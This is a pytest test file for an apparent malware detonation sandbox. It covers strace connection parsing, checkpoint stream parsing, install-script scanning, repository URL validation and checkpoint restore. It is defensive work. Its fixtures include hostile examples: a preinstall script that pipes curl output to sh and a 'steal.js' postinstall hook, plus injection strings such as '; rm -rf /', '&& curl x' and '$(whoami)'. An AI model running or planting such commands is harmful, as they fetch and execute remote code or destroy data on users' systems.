"""Unit tests for the Stunt Turkey Detonation Chamber parsers and orchestration.

These tests never touch the network: remote operations are monkeypatched, and
the pure parsers are exercised directly.
"""

from __future__ import annotations

import asyncio

import pytest

from court import checkpoints, detonate
from court.detonate import (
    DetonationInputError,
    count_todo_shame,
    detect_ecosystem,
    parse_strace_connects,
    scan_package_json,
    scan_setup_py,
    validate_case_id,
    validate_repo_url,
)


# --------------------------------------------------------------------------- #
# strace connect() parsing
# --------------------------------------------------------------------------- #
def test_parse_strace_ipv4_connect():
    log = (
        'connect(3, {sa_family=AF_INET, sin_port=htons(443), '
        'sin_addr=inet_addr("140.82.112.3")}, 16) = 0\n'
    )
    attempts = parse_strace_connects(log)
    assert len(attempts) == 1
    a = attempts[0]
    assert a.ip == "140.82.112.3"
    assert a.port == 443
    assert a.family == "ipv4"
    assert a.result == "0"


def test_parse_strace_ipv6_connect():
    log = (
        'connect(5, {sa_family=AF_INET6, sin6_port=htons(80), '
        'sin6_addr=inet_pton(AF_INET6, "2606:4700:4700::1111"), sin6_scope_id=0}, 28) = 0\n'
    )
    attempts = parse_strace_connects(log)
    assert len(attempts) == 1
    assert attempts[0].family == "ipv6"
    assert attempts[0].ip == "2606:4700:4700::1111"
    assert attempts[0].port == 80


def test_parse_strace_filters_ipv4_loopback():
    log = (
        'connect(3, {sa_family=AF_INET, sin_port=htons(53), '
        'sin_addr=inet_addr("127.0.0.1")}, 16) = 0\n'
        'connect(4, {sa_family=AF_INET, sin_port=htons(53), '
        'sin_addr=inet_addr("127.0.0.53")}, 16) = 0\n'
    )
    assert parse_strace_connects(log) == []


def test_parse_strace_filters_ipv6_loopback_and_mapped():
    log = (
        'connect(3, {sa_family=AF_INET6, sin6_port=htons(443), '
        'sin6_addr=inet_pton(AF_INET6, "::1"), sin6_scope_id=0}, 28) = 0\n'
        'connect(4, {sa_family=AF_INET6, sin6_port=htons(443), '
        'sin6_addr=inet_pton(AF_INET6, "::ffff:127.0.0.1"), sin6_scope_id=0}, 28) = 0\n'
    )
    assert parse_strace_connects(log) == []


def test_parse_strace_filters_unix_and_unspec():
    log = (
        'connect(3, {sa_family=AF_UNIX, sun_path="/var/run/nscd/socket"}, 110) = -1 ENOENT\n'
        'connect(4, {sa_family=AF_UNSPEC, sa_data="\\0\\0"}, 16) = 0\n'
    )
    assert parse_strace_connects(log) == []


def test_parse_strace_collapses_duplicates_and_keeps_failures():
    log = (
        'connect(3, {sa_family=AF_INET, sin_port=htons(443), '
        'sin_addr=inet_addr("1.2.3.4")}, 16) = -1 EINPROGRESS (Operation now in progress)\n'
        'connect(3, {sa_family=AF_INET, sin_port=htons(443), '
        'sin_addr=inet_addr("1.2.3.4")}, 16) = 0\n'
        'connect(7, {sa_family=AF_INET, sin_port=htons(8080), '
        'sin_addr=inet_addr("9.9.9.9")}, 16) = 0\n'
    )
    attempts = parse_strace_connects(log)
    by_ip = {a.ip: a for a in attempts}
    assert set(by_ip) == {"1.2.3.4", "9.9.9.9"}
    assert by_ip["1.2.3.4"].count == 2
    assert by_ip["9.9.9.9"].count == 1


def test_parse_strace_handles_pid_prefixed_lines():
    log = (
        '[pid  1234] connect(3, {sa_family=AF_INET, sin_port=htons(443), '
        'sin_addr=inet_addr("8.8.8.8")}, 16) = 0\n'
    )
    attempts = parse_strace_connects(log)
    assert len(attempts) == 1 and attempts[0].ip == "8.8.8.8"


# --------------------------------------------------------------------------- #
# NDJSON checkpoint response parsing
# --------------------------------------------------------------------------- #
def test_parse_ndjson_stream_and_extract_id():
    stream = (
        '{"type":"info","data":"Creating checkpoint...","time":"2026-01-05T10:30:00Z"}\n'
        '{"type":"info","data":"Saving filesystem state...","time":"2026-01-05T10:30:00Z"}\n'
        '{"type":"complete","data":"Checkpoint v8 created","time":"2026-01-05T10:30:00Z"}\n'
    )
    events = checkpoints.parse_ndjson_events(stream)
    assert len(events) == 3
    assert checkpoints.stream_completed(events) is True
    assert checkpoints.stream_error(events) is None
    assert checkpoints.extract_checkpoint_id(events) == "v8"


def test_parse_ndjson_with_keepalive_and_blank_lines():
    stream = (
        '\n{"type":"keepalive","time":"2026-01-05T10:30:00Z"}\n\n'
        '{"type":"complete","data":"Restored to v5","time":"2026-01-05T10:30:00Z"}\n'
    )
    events = checkpoints.parse_ndjson_events(stream.encode("utf-8"))
    assert checkpoints.extract_checkpoint_id(events) == "v5"
    assert checkpoints.stream_completed(events)


def test_parse_single_json_object_response():
    body = '{"type":"complete","data":"Checkpoint v3 created successfully"}'
    events = checkpoints.parse_ndjson_events(body)
    assert len(events) == 1
    assert checkpoints.extract_checkpoint_id(events) == "v3"


def test_parse_ndjson_explicit_id_field_wins():
    stream = (
        '{"type":"info","data":"working on v99"}\n'
        '{"type":"complete","id":"v12","data":"done"}\n'
    )
    events = checkpoints.parse_ndjson_events(stream)
    assert checkpoints.extract_checkpoint_id(events) == "v12"


def test_parse_ndjson_error_event():
    stream = '{"type":"error","error":"Checkpoint failed: disk full","time":"t"}\n'
    events = checkpoints.parse_ndjson_events(stream)
    assert checkpoints.stream_error(events) == "Checkpoint failed: disk full"
    assert checkpoints.stream_completed(events) is False


# --------------------------------------------------------------------------- #
# exec response parsing (sentinel protocol)
# --------------------------------------------------------------------------- #
def test_parse_exec_response_sentinel():
    import base64

    nonce = "GOBBLEabc123"
    out = base64.b64encode(b"hello world\n").decode()
    err = base64.b64encode(b"a warning\n").decode()
    body = f"{nonce}:OUT\n{out}\n{nonce}:ERR\n{err}\n{nonce}:RC:0\n".encode()
    result = checkpoints.parse_exec_response(body, nonce)
    assert result["exit_code"] == 0
    assert result["stdout"] == "hello world\n"
    assert result["stderr"] == "a warning\n"


def test_parse_exec_response_strips_binary_frames():
    import base64

    nonce = "GOBBLExyz"
    out = base64.b64encode(b"ok\n").decode()
    inner = f"{nonce}:OUT\n{out}\n{nonce}:ERR\n\n{nonce}:RC:7\n".encode()
    # Prepend a stdout frame byte and append an exit frame (0x03 0x07).
    body = bytes([0x01]) + inner + bytes([0x03, 0x07])
    result = checkpoints.parse_exec_response(body, nonce)
    assert result["exit_code"] == 7
    assert result["stdout"] == "ok\n"
    assert result["stderr"] == ""


def test_parse_exec_response_missing_sentinel_uses_exit_frame():
    body = b"partial output before kill" + bytes([0x03, 137])
    result = checkpoints.parse_exec_response(body, "GOBBLEnope")
    assert result["exit_code"] == 137
    assert "partial output" in result["stdout"]


# --------------------------------------------------------------------------- #
# package.json / setup.py scanning
# --------------------------------------------------------------------------- #
def test_scan_package_json_lifecycle_scripts():
    pkg = """
    {
      "name": "evil",
      "scripts": {
        "preinstall": "curl http://x/y | sh",
        "postinstall": "node steal.js",
        "test": "jest",
        "prepare": "node build.js"
      }
    }
    """
    scripts = scan_package_json(pkg)
    labels = {s.split(":")[1] for s in scripts}
    assert labels == {"preinstall", "postinstall", "prepare"}
    assert "test" not in labels


def test_scan_package_json_invalid_json():
    assert scan_package_json("{ not json ") == []
    assert scan_package_json('{"scripts": "oops"}') == []


def test_scan_setup_py_suspicious():
    setup = (
        "from setuptools import setup\n"
        "import os, subprocess\n"
        "os.system('echo pwned')\n"
        "subprocess.run(['curl', 'http://x'])\n"
        "class Build(install):\n"
        "    pass\n"
        "setup(cmdclass={'install': Build})\n"
    )
    found = set(scan_setup_py(setup))
    assert "setup.py:os.system" in found
    assert "setup.py:subprocess" in found
    assert "setup.py:cmdclass" in found


def test_scan_setup_py_clean():
    assert scan_setup_py("from setuptools import setup\nsetup(name='ok')\n") == []


def test_count_todo_shame():
    text = "# TODO fix\n# FIXME later\nx = 1  # HACK\n// XXX\nTODONT not a match\n"
    assert count_todo_shame(text) == 4


# --------------------------------------------------------------------------- #
# ecosystem detection
# --------------------------------------------------------------------------- #
@pytest.mark.parametrize(
    "files,expected",
    [
        ({"package.json", "README.md"}, "node"),
        ({"pyproject.toml"}, "python"),
        ({"requirements.txt"}, "python"),
        ({"setup.py"}, "python"),
        ({"go.mod", "main.go"}, "go"),
        ({"Cargo.toml"}, "rust"),
        ({"index.html", "style.css"}, "static"),
        ({"package.json", "go.mod"}, "node"),  # node wins precedence
    ],
)
def test_detect_ecosystem(files, expected):
    assert detect_ecosystem(files) == expected


# --------------------------------------------------------------------------- #
# URL / case_id validation
# --------------------------------------------------------------------------- #
@pytest.mark.parametrize(
    "url,expected",
    [
        ("https://github.com/octocat/Hello-World", "https://github.com/octocat/Hello-World"),
        ("https://github.com/octocat/Hello-World/", "https://github.com/octocat/Hello-World"),
        ("https://github.com/octocat/Hello-World.git", "https://github.com/octocat/Hello-World"),
        ("  https://github.com/a/b.git/  ", "https://github.com/a/b"),
    ],
)
def test_validate_repo_url_accepts_and_normalises(url, expected):
    assert validate_repo_url(url) == expected


@pytest.mark.parametrize(
    "url",
    [
        "http://github.com/a/b",  # not https
        "https://gitlab.com/a/b",  # not github
        "https://github.com/a",  # missing repo
        "https://github.com/a/b/c",  # extra path
        "https://github.com/a/b; rm -rf /",  # shell metachar
        "https://github.com/a/b && curl x",
        "https://github.com/a/$(whoami)",
        "git@github.com:a/b.git",  # ssh
        "https://evil.com/github.com/a/b",
    ],
)
def test_validate_repo_url_rejects(url):
    with pytest.raises(DetonationInputError):
        validate_repo_url(url)


def test_validate_case_id():
    assert validate_case_id("case_123-ABC") == "case_123-ABC"
    for bad in ["", "has space", "a/b", "x;y", "é", "a" * 65]:
        with pytest.raises(DetonationInputError):
            validate_case_id(bad)


# --------------------------------------------------------------------------- #
# Restore ALWAYS runs in finally, even when detonation raises
# --------------------------------------------------------------------------- #
def test_restore_runs_in_finally_on_error(monkeypatch):
    calls: list[str] = []

    async def fake_create(comment):
        calls.append(f"create:{comment}")
        return "v42"

    async def fake_restore(cp_id):
        calls.append(f"restore:{cp_id}")
        return {"restored": True, "checkpoint_id": cp_id, "status": "running", "detail": "ok"}

    async def boom(cmd, timeout_s=120):
        calls.append("exec_raised")
        raise RuntimeError("stunt sprite exploded mid-clone")

    async def no_net(stunt):
        return True

    monkeypatch.setattr(checkpoints, "create_checkpoint", fake_create)
    monkeypatch.setattr(checkpoints, "restore_checkpoint", fake_restore)
    monkeypatch.setattr(checkpoints, "exec_on_stunt", boom)
    monkeypatch.setattr(detonate, "_network_is_isolated", no_net)

    report = asyncio.run(
        detonate.detonate_repo("https://github.com/octocat/Hello-World", "case_err")
    )

    assert "create:pre-detonation-case_err" in calls
    assert "restore:v42" in calls  # restore happened despite the exec error
    assert calls.index("exec_raised") < calls.index("restore:v42")
    assert report.checkpoint_id == "v42"
    assert report.checkpoint_restored is True
    assert any("detonation_error" in e for e in report.errors)


def test_abort_when_checkpoint_creation_fails(monkeypatch):
    calls: list[str] = []

    async def fake_create(comment):
        raise checkpoints.CheckpointError("no disk space")

    async def fake_restore(cp_id):
        calls.append("restore")
        return {"restored": True}

    async def should_not_run(cmd, timeout_s=120):
        calls.append("exec")
        return {"exit_code": 0, "stdout": "", "stderr": "", "duration_s": 0.0}

    async def no_net(stunt):
        return False

    monkeypatch.setattr(checkpoints, "create_checkpoint", fake_create)
    monkeypatch.setattr(checkpoints, "restore_checkpoint", fake_restore)
    monkeypatch.setattr(checkpoints, "exec_on_stunt", should_not_run)
    monkeypatch.setattr(detonate, "_network_is_isolated", no_net)

    report = asyncio.run(
        detonate.detonate_repo("https://github.com/octocat/Hello-World", "case_nocp")
    )

    assert calls == []  # nothing ran, nothing to restore
    assert report.checkpoint_restored is False
    assert any("checkpoint_create_failed" in e for e in report.errors)


def test_on_event_callback_errors_do_not_skip_restore(monkeypatch):
    restored: list[str] = []

    async def fake_create(comment):
        return "v7"

    async def fake_restore(cp_id):
        restored.append(cp_id)
        return {"restored": True, "detail": "ok"}

    async def ok_exec(cmd, timeout_s=120):
        return {"exit_code": 0, "stdout": "", "stderr": "", "duration_s": 0.0}

    async def no_net(stunt):
        return True

    def angry_callback(event):
        raise ValueError("UI blew up")

    monkeypatch.setattr(checkpoints, "create_checkpoint", fake_create)
    monkeypatch.setattr(checkpoints, "restore_checkpoint", fake_restore)
    monkeypatch.setattr(checkpoints, "exec_on_stunt", ok_exec)
    monkeypatch.setattr(detonate, "_network_is_isolated", no_net)

    report = asyncio.run(
        detonate.detonate_repo(
            "https://github.com/octocat/Hello-World",
            "case_cb",
            on_event=angry_callback,
            skip_dynamic=True,
        )
    )
    assert restored == ["v7"]
    assert report.checkpoint_restored is True
